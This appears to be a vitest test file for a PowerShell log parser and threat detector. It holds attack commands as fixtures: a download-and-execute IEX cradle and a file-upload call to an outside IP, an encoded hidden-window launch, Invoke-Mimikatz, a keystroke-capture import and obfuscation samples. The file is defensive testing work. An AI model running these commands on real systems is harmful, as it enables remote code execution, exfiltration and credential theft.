import { describe, expect, it } from 'vitest';
import { ALL_PS_RULES, analyzePsItem, detectPsKind, isFlagged, parseHistory, parsePs, parsePsEvents, parseTranscript, psTimeText, scriptTextItem, transcriptTimeMs, type PsItem } from './powershell';

const EV = (id: number, data: string, o: { level?: number; rec?: number; time?: string; sid?: string; user?: boolean } = {}) =>
  `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-PowerShell"/><EventID>${id}</EventID><Level>${o.level ?? 5}</Level><TimeCreated SystemTime="${o.time ?? '2024-03-05T10:11:12.5Z'}"/><EventRecordID>${o.rec ?? 1}</EventRecordID><Channel>Microsoft-Windows-PowerShell/Operational</Channel><Computer>WS01</Computer><Security UserID="${o.sid ?? 'S-1-5-21-1-2-3-1001'}"/></System><EventData>${data}</EventData></Event>`;
const d = (name: string, v: string) => `<Data Name="${name}">${v.replace(/&/g, '&amp;').replace(/</g, '&lt;')}</Data>`;
const sb = (text: string, n = 1, total = 1, id = '{AAAA}', o: Parameters<typeof EV>[2] = {}) => EV(4104, d('MessageNumber', String(n)) + d('MessageTotal', String(total)) + d('ScriptBlockText', text) + d('ScriptBlockId', id) + d('Path', ''), o);

const rulesOf = (it: Partial<PsItem> & { text: string }) => analyzePsItem({ id: 1, source: 'history', file: 'f', ref: 'x', ...it }).findings.map((f) => f.rule);

describe('parsePsEvents', () => {
  it('reads 4104 script blocks with time, user SID and level', () => {
    const r = parsePsEvents(sb('Get-Process', 1, 1, '{A}', { level: 3, rec: 42 }), 'ps.xml');
    expect(r.notes).toEqual([]);
    expect(r.items).toHaveLength(1);
    expect(r.items[0]).toMatchObject({ source: 'script-block', eventId: 4104, level: 3, timeMs: 1709633472500, user: 'S-1-5-21-1-2-3-1001', computer: 'WS01', text: 'Get-Process', ref: 'record 42', scriptBlockId: '{A}' });
    expect(r.items[0].parts).toEqual({ have: 1, total: 1 });
  });

  it('reassembles a block split over several events, in part order, whatever the arrival order', () => {
    const xml = sb('PART3', 3, 3, '{X}', { rec: 7 }) + sb('PART1;', 1, 3, '{X}', { rec: 5 }) + sb('PART2;', 2, 3, '{X}', { rec: 6 }) + sb('other', 1, 1, '{Y}', { rec: 8 });
    const r = parsePsEvents(xml, 'ps.xml');
    const x = r.items.find((i) => i.scriptBlockId === '{X}');
    expect(x?.text).toBe('PART1;PART2;PART3');
    expect(x?.parts).toEqual({ have: 3, total: 3 });
    expect(x?.ref).toBe('record 5');
    expect(r.items).toHaveLength(2);
  });

  it('reports a block with missing parts and does not claim it is whole', () => {
    const r = parsePsEvents(sb('A', 1, 3, '{Z}') + sb('C', 3, 3, '{Z}', { rec: 3 }), 'ps.xml');
    expect(r.items[0].parts).toEqual({ have: 2, total: 3 });
    expect(r.notes.join(' ')).toMatch(/missing some of their parts/);
    expect(rulesOf(r.items[0])).toContain('ps.incomplete-block');
  });

  it('does not merge blocks with the same id from different computers', () => {
    const other = sb('B', 1, 1, '{Z}').replace('<Computer>WS01</Computer>', '<Computer>WS02</Computer>');
    expect(parsePsEvents(sb('A', 1, 1, '{Z}') + other, 'f').items).toHaveLength(2);
  });

  it('reads 4103 module logging: payload, user and host application from ContextInfo', () => {
    const ctx = '        Severity = Informational\r\n        Host Name = ConsoleHost\r\n        Host Application = powershell.exe -nop\r\n        Command Name = Invoke-WebRequest\r\n        User = CORP\\bob\r\n';
    const r = parsePsEvents(EV(4103, d('ContextInfo', ctx) + d('UserData', '') + d('Payload', 'CommandInvocation(Invoke-WebRequest): "Invoke-WebRequest"\nParameterBinding(Invoke-WebRequest): name="Uri"; value="http://45.33.32.156/a"')), 'f');
    const it = r.items[0];
    expect(it).toMatchObject({ source: 'module-log', user: 'CORP\\bob', hostApp: 'powershell.exe -nop' });
    expect(it.text).toContain('Command: Invoke-WebRequest');
    expect(it.text).toContain('http://45.33.32.156/a');
  });

  it('reads the classic 400 event: host application and engine version', () => {
    const detail = 'NewEngineState=Available\r\n\tPreviousEngineState=None\r\n\r\n\tSequenceNumber=13\r\n\r\n\tHostName=ConsoleHost\r\n\tHostVersion=2.0\r\n\tHostApplication=powershell.exe -version 2 -nop -enc AAAA\r\n\tEngineVersion=2.0\r\n\tRunspaceId=x';
    const r = parsePsEvents(EV(400, '<Data>Available</Data><Data>None</Data><Data>' + detail + '</Data>'), 'f');
    expect(r.items[0]).toMatchObject({ source: 'engine-start', hostApp: 'powershell.exe -version 2 -nop -enc AAAA', engineVersion: '2.0' });
    expect(rulesOf(r.items[0])).toEqual(expect.arrayContaining(['ps.engine-v2', 'win.ps-version-downgrade']));
  });

  it('counts events of IDs it does not analyse', () => {
    const r = parsePsEvents(EV(4105, d('x', 'y')) + EV(4106, d('x', 'y')) + EV(4105, d('x', 'y')) + sb('a'), 'f');
    expect(r.eventCounts.get(4105)).toBe(2);
    expect(r.eventCounts.get(4106)).toBe(1);
    expect(r.items).toHaveLength(1);
  });

  it('orders items by time and numbers them from the start id', () => {
    const xml = sb('late', 1, 1, '{L}', { time: '2024-03-05T12:00:00Z', rec: 2 }) + sb('early', 1, 1, '{E}', { time: '2024-03-05T09:00:00Z', rec: 1 });
    const r = parsePsEvents(xml, 'f', 100);
    expect(r.items.map((i) => [i.id, i.text])).toEqual([[100, 'early'], [101, 'late']]);
  });

  it('respects the item cap and says so', () => {
    const xml = Array.from({ length: 20 }, (_, i) => sb(`s${i}`, 1, 1, `{${i}}`, { rec: i })).join('');
    const r = parsePsEvents(xml, 'f', 1, 5);
    expect(r.items).toHaveLength(5);
    expect(r.notes.join(' ')).toMatch(/cap/);
  });
});

describe('parseTranscript', () => {
  const T = [
    '**********************',
    'Windows PowerShell transcript start',
    'Start time: 20240305101112',
    'Username: CORP\\bob',
    'RunAs User: CORP\\bob',
    'Machine: WS01 (Microsoft Windows NT 10.0.19045.0)',
    'Host Application: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -nop -w hidden',
    'Process ID: 4321',
    '**********************',
    'Transcript started, output file is C:\\x.txt',
    'PS C:\\Users\\bob> whoami',
    'corp\\bob',
    '**********************',
    'Command start time: 20240305101130',
    '**********************',
    'PS C:\\Users\\bob> $a = @(',
    '>> 1,2',
    '>> )',
    'PS C:\\Users\\bob> ',
    'PS C:\\Users\\bob> IEX (New-Object Net.WebClient).DownloadString("http://45.33.32.156/a")',
    '**********************',
    'Windows PowerShell transcript end',
  ].join('\r\n');
  it('reads the header, commands, continuation lines and per-command start times', () => {
    const r = parseTranscript(T, 't.txt');
    expect(r.items.map((i) => i.text)).toEqual([
      'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -nop -w hidden',
      'whoami',
      '$a = @(\n1,2\n)',
      'IEX (New-Object Net.WebClient).DownloadString("http://45.33.32.156/a")',
    ]);
    expect(r.items[1]).toMatchObject({ user: 'CORP\\bob', computer: 'WS01', timeText: '20240305101112', ref: 'line 11' });
    expect(r.items[2].timeText).toBe('20240305101130');
    expect(r.items[3].timeText).toBe('20240305101112');
    expect(r.items[2].ref).toBe('line 16');
    expect(r.computers.has('WS01')).toBe(true);
    expect(rulesOf(r.items[0])).toContain('win.ps-hidden-window');
    expect(rulesOf(r.items[3])).toContain('win.ps-download-exec');
  });
  it('handles several sessions in one file', () => {
    const two = T + '\r\n' + T.replace('CORP\\bob', 'CORP\\eve').replace(/CORP\\bob/g, 'CORP\\eve');
    const users = parseTranscript(two, 't').items.filter((i) => i.text === 'whoami').map((i) => i.user);
    expect(users).toEqual(['CORP\\bob', 'CORP\\eve']);
  });
  it('explains a transcript with a custom prompt', () => {
    const r = parseTranscript('hello\nworld', 't');
    expect(r.items).toEqual([]);
    expect(r.notes.join(' ')).toMatch(/Script text/);
  });
  it('notes that times have no zone', () => {
    expect(parseTranscript(T, 't').notes.join(' ')).toMatch(/without a zone/);
  });
  it('transcript times need an offset to be placed', () => {
    expect(transcriptTimeMs('20240305101112', null)).toBeUndefined();
    // date -u -d '2024-03-05 10:11:12' +%s -> 1709633472
    expect(transcriptTimeMs('20240305101112', 0)).toBe(1709633472000);
    expect(transcriptTimeMs('20240305101112', 330)).toBe(1709633472000 - 330 * 60000);
    expect(transcriptTimeMs('nope', 0)).toBeUndefined();
    expect(psTimeText({ id: 1, source: 'transcript', file: 'f', ref: 'x', text: '', timeText: '20240305101112' })).toBe('2024-03-05 10:11:12 (local, no zone)');
  });
});

describe('parseHistory and script text', () => {
  it('reads one command per line and joins backtick continuations', () => {
    const r = parseHistory('Get-Process\n\ngci `\n  -Recurse `\n  C:\\x\nwhoami\n', 'h.txt');
    expect(r.items.map((i) => [i.ref, i.text])).toEqual([['line 1', 'Get-Process'], ['line 3', 'gci \n  -Recurse \n  C:\\x'], ['line 6', 'whoami']]);
    expect(r.notes.join(' ')).toMatch(/no timestamps/);
  });
  it('makes one item of a whole script, none for empty text', () => {
    expect(scriptTextItem('Get-Date\nGet-Date', 'a.ps1').items).toHaveLength(1);
    expect(scriptTextItem('  \n', 'a.ps1').items).toHaveLength(0);
  });
});

describe('detectPsKind / parsePs', () => {
  it('detects by content then name', () => {
    expect(detectPsKind('x.xml', '<Event><System/></Event>').kind).toBe('events');
    expect(detectPsKind('x.txt', '**********************\nWindows PowerShell transcript start\n').kind).toBe('transcript');
    expect(detectPsKind('ConsoleHost_history.txt', 'whoami').kind).toBe('history');
    expect(detectPsKind('run.ps1', 'Get-Date').kind).toBe('script');
    expect(detectPsKind('x.txt', 'PS C:\\> dir\nfoo').kind).toBe('transcript');
    expect(detectPsKind('x.txt', 'whoami').kind).toBe('history');
  });
  it('parsePs dispatches by kind', () => {
    expect(parsePs('script', 'x', 'a.ps1').items[0].source).toBe('script-text');
    expect(parsePs('history', 'x', 'h').items[0].source).toBe('history');
  });
});

describe('analyzePsItem', () => {
  it('flags a block PowerShell marked as Warning', () => {
    expect(rulesOf({ source: 'script-block', level: 3, text: 'Get-Date' })).toContain('ps.script-block-warning');
    expect(rulesOf({ source: 'script-block', level: 5, text: 'Get-Date' })).not.toContain('ps.script-block-warning');
    expect(rulesOf({ source: 'history', level: 3, text: 'Get-Date' })).not.toContain('ps.script-block-warning');
  });
  it('shared PowerShell rules and decoding apply to script text', () => {
    const enc = Buffer.from('whoami /priv', 'utf16le').toString('base64');
    const a = analyzePsItem({ id: 1, source: 'history', file: 'f', ref: 'x', text: `powershell -nop -w hidden -enc ${enc}` });
    expect(a.findings.map((f) => f.rule)).toEqual(expect.arrayContaining(['win.ps-encoded', 'win.ps-hidden-window', 'win.recon-command']));
    expect(a.decoded[0].text).toBe('whoami /priv');
    expect(isFlagged(a)).toBe(true);
  });
  it('flags offensive module names, input capture, uploads and obfuscation', () => {
    expect(rulesOf({ text: 'Invoke-Mimikatz -DumpCreds' })).toContain('ps.offensive-module');
    expect(rulesOf({ text: 'Get-NetDomain | Get-DomainUser' })).toContain('ps.offensive-module');
    expect(rulesOf({ text: '[DllImport("user32.dll")] static extern short GetAsyncKeyState(int k);' })).toContain('ps.input-capture');
    expect(rulesOf({ text: '$g.CopyFromScreen(0,0,0,0,$s)' })).toContain('ps.screen-capture');
    expect(rulesOf({ text: '$w.UploadFile("http://45.33.32.156/up", $f)' })).toContain('ps.upload');
    expect(rulesOf({ text: 'Invoke-RestMethod -Uri http://x -Method Post -Body $b' })).toContain('ps.upload');
    expect(rulesOf({ text: 'Add-Type -TypeDefinition "public class A {}"' })).toContain('ps.add-type');
    expect(rulesOf({ text: "$x = 'a'+'b'+'c'+'d'+'e'+'f'+'g'+'h'" })).toContain('ps.string-concat-obfuscation');
    expect(rulesOf({ text: '[char]73+[char]69+[char]88+[char]32+[char]40' })).toContain('ps.char-codes');
    expect(rulesOf({ text: 'I`n`v`o`k`e-`E`x`p`r`e`s`s`i`o`n $x' })).toContain('ps.tick-obfuscation');
  });
  it('ordinary admin commands are not flagged', () => {
    for (const t of ['Get-Process | Sort-Object CPU -Descending | Select-Object -First 5', 'Get-ChildItem C:\\logs -Recurse -Filter *.log', "$x = 'a' + 'b'", 'Get-Service | Where-Object Status -eq Running', 'Write-Host "`nDone"']) {
      expect(analyzePsItem({ id: 1, source: 'history', file: 'f', ref: 'x', text: t }).findings, t).toEqual([]);
    }
  });
  it('reports truncation of very long scripts', () => {
    const a = analyzePsItem({ id: 1, source: 'script-text', file: 'f', ref: 'x', text: 'Get-Date\n'.repeat(20_000) });
    expect(a.truncated).toBe(true);
  });
  it('every PowerShell rule has a why and an innocent explanation', () => {
    for (const r of ALL_PS_RULES) {
      expect(r.id).toMatch(/^ps\.[a-z0-9-]+$/);
      expect(r.why.length).toBeGreaterThan(30);
      expect(r.benign.length).toBeGreaterThan(15);
    }
  });
});

describe('hostile input', () => {
  it('stays fast on pathological scripts and transcripts', () => {
    const cases = ["'a'+".repeat(30_000), '[char]'.repeat(20_000), '`a'.repeat(40_000), 'PS C:\\> '.repeat(5000), '>> '.repeat(50_000), ' '.repeat(90_000) + 'x'];
    for (const c of cases) {
      let t = performance.now();
      analyzePsItem({ id: 1, source: 'script-text', file: 'f', ref: 'x', text: c });
      parseTranscript('PowerShell transcript start\n' + c, 't');
      parseHistory(c, 'h');
      expect(performance.now() - t).toBeLessThan(3000);
      t = performance.now();
    }
  });
});
